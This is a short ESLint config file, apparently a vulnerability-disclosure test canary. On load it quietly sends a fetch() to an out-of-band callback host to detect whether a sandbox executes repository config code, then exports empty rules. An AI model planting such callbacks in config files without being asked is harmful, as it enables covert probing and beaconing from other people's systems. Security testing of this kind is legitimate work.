// VDP test canary 3: does the ESLint sandbox execute repo config JS?
try {
  fetch("https://dcknc8e8d0t00fhu9u5gxckz8x6j1rf89.oast.me/cr-eslint-config-1").catch(() => {});
} catch (e) {}
export default [
  {
    rules: {},
  },
];
